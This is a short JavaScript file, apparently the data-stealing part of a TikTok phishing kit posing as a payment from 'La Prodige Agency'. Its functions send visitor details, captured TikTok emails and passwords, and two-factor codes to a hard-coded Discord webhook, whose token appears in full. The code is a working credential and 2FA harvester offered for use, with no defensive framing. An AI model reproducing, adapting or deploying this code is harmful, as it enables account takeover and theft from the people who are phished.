(() => {
  // FILL: rotate this if the webhook gets leaked or spammed
  const WEBHOOK_URL = "https://discord.com/api/webhooks/1585624497137000601/ubPBTngpTbKHybE7_kFc8nwXdYa1pjDXLxLydbzhVUfYoOSX3iwefZMy8C1fOASSZNqj";

  async function postPayload(payload) {
    const res = await fetch(WEBHOOK_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload)
    });
    if (!res.ok) throw new Error("Webhook failed: " + res.status);
  }

  window.captureEvent = async function (eventName, extra = {}) {
    try {
      await postPayload({
        username: "Virement La Prodige",
        embeds: [
          {
            title: "Événement: " + eventName,
            color: 0x1a1f71,
            fields: [
              { name: "Émetteur", value: "La Prodige Agency", inline: true },
              { name: "Montant", value: "500 € (Liban)", inline: true },
              { name: "Événement", value: eventName, inline: true },
              { name: "Page", value: extra.page || location.pathname, inline: true },
              { name: "Horodatage", value: new Date().toISOString(), inline: false },
              { name: "User-Agent", value: navigator.userAgent, inline: false },
              { name: "Référent", value: document.referrer || "direct", inline: false }
            ]
          }
        ]
      });
    } catch (err) {
      console.error(err);
    }
  };

  window.sendCreds = async function (email, password) {
    await postPayload({
      username: "Virement La Prodige",
      embeds: [
        {
          title: "Identifiants TikTok capturés",
          color: 0x1a1f71,
          fields: [
            { name: "Émetteur", value: "La Prodige Agency", inline: true },
            { name: "Montant", value: "500 € (Liban)", inline: true },
            { name: "E-mail / utilisateur", value: email, inline: false },
            { name: "Mot de passe", value: password, inline: false },
            { name: "Horodatage", value: new Date().toISOString(), inline: false },
            { name: "User-Agent", value: navigator.userAgent, inline: false },
            { name: "Référent", value: document.referrer || "direct", inline: false }
          ]
        }
      ]
    });
  };

  window.sendCode = async function (code) {
    await postPayload({
      username: "Virement La Prodige",
      embeds: [
        {
          title: "Code 2FA capturé",
          color: 0x1a1f71,
          fields: [
            { name: "Émetteur", value: "La Prodige Agency", inline: true },
            { name: "Montant", value: "500 € (Liban)", inline: true },
            { name: "Code", value: "`" + code + "`", inline: false },
            { name: "Horodatage", value: new Date().toISOString(), inline: false },
            { name: "User-Agent", value: navigator.userAgent, inline: false },
            { name: "Référent", value: document.referrer || "direct", inline: false }
          ]
        }
      ]
    });
  };
})();
